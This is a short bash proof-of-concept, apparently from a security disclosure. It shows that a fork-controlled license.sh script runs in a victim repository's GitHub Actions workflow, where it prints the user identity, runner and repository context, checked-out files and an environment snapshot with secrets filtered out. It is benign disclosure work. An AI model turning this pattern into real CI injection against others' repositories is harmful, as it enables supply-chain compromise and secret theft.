#!/bin/bash
# PoC: fork-controlled .github/workflows/license.sh executed in victim's Actions
# context by the License workflow (see .github/workflows/license.yml).
# This script is benign: it prints a runtime snapshot and exits 0.

set -u

echo "============================================================"
echo "PoC: attacker-controlled license.sh executed"
echo "============================================================"
echo
echo "[identity]"
echo "  whoami: $(whoami)"
echo "  id:     $(id)"
echo "  host:   $(hostname)"
echo "  pwd:    $(pwd)"
echo
echo "[actions context]"
echo "  repo:              ${GITHUB_REPOSITORY:-unset}"
echo "  event:             ${GITHUB_EVENT_NAME:-unset}"
echo "  ref:               ${GITHUB_REF:-unset}"
echo "  head_ref:          ${GITHUB_HEAD_REF:-unset}"
echo "  base_ref:          ${GITHUB_BASE_REF:-unset}"
echo "  actor:             ${GITHUB_ACTOR:-unset}"
echo "  triggering_actor:  ${GITHUB_TRIGGERING_ACTOR:-unset}"
echo "  run_id:            ${GITHUB_RUN_ID:-unset}"
echo "  runner_name:       ${RUNNER_NAME:-unset}"
echo "  runner_os:         ${RUNNER_OS:-unset}"
echo "  runner_arch:       ${RUNNER_ARCH:-unset}"
echo "  workspace:         ${GITHUB_WORKSPACE:-unset}"
echo
echo "[checked-out tree (first 20 files)]"
git ls-files 2>/dev/null | head -20
echo
echo "[env snapshot, secrets redacted]"
env | grep -E '^(GITHUB_|RUNNER_|CI|HOME|USER|SHELL)' | grep -viE '(TOKEN|KEY|SECRET|AUTH|PASSWORD)' | sort
echo
echo "============================================================"
echo "END OF PoC"
echo "============================================================"
exit 0
